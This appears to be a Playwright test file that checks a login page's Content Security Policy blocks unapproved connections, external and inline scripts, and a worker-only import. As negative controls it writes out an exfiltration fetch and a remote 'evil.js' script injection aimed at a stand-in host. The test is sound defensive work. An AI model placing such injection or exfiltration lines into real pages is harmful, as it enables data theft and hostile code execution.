import {expect, test} from '@playwright/test'
import {cspViolations, requests, state, trackCspViolations} from '../helpers'

test.describe('CSP negative controls', () => {
  test('blocks unapproved connections, scripts, and inline JavaScript with violations', async ({browser}) => {
    const context = await browser.newContext({ignoreHTTPSErrors: true})
    const page = await context.newPage()
    await trackCspViolations(page)
    await page.goto(`${state.canonical}/login`)

    const gstaticBefore = requests().filter((request) => request.service === 'gstatic').length

    await page.evaluate(() => {
      void fetch('https://unapproved.example/exfil').catch(() => undefined)
    })
    await page.evaluate(() => {
      const script = document.createElement('script')
      script.src = 'https://unapproved.example/evil.js'
      document.head.appendChild(script)
    })
    await page.evaluate((workerImport) => {
      const script = document.createElement('script')
      script.src = workerImport
      document.head.appendChild(script)
    }, state.workerImports[0])
    await page.evaluate(() => {
      const script = document.createElement('script')
      script.textContent = 'window.__vidiInlineRan = true'
      document.head.appendChild(script)
    })

    await expect.poll(async () => (await cspViolations(page)).length, {timeout: 10_000}).toBeGreaterThanOrEqual(4)

    const violations = await cspViolations(page)
    expect(
      violations.some(
        (violation) =>
          violation.violatedDirective.startsWith('connect-src') &&
          violation.blockedURI.includes('unapproved.example'),
      ),
    ).toBe(true)
    expect(
      violations.filter(
        (violation) =>
          violation.violatedDirective.startsWith('script-src') &&
          violation.blockedURI.includes('unapproved.example'),
      ).length,
    ).toBeGreaterThan(0)
    // The document policy never receives the worker-only gstatic allowance.
    expect(
      violations.filter(
        (violation) =>
          violation.violatedDirective.startsWith('script-src') &&
          violation.blockedURI.includes('www.gstatic.com'),
      ).length,
    ).toBeGreaterThan(0)
    expect(
      violations.filter((violation) => violation.violatedDirective.startsWith('script-src')).length,
    ).toBeGreaterThanOrEqual(3)

    expect(
      await page.evaluate(() => (window as unknown as {__vidiInlineRan?: boolean}).__vidiInlineRan),
    ).toBeUndefined()
    await page.waitForTimeout(1_000)
    expect(requests().filter((request) => request.service === 'gstatic').length).toBe(gstaticBefore)
    await context.close()
  })
})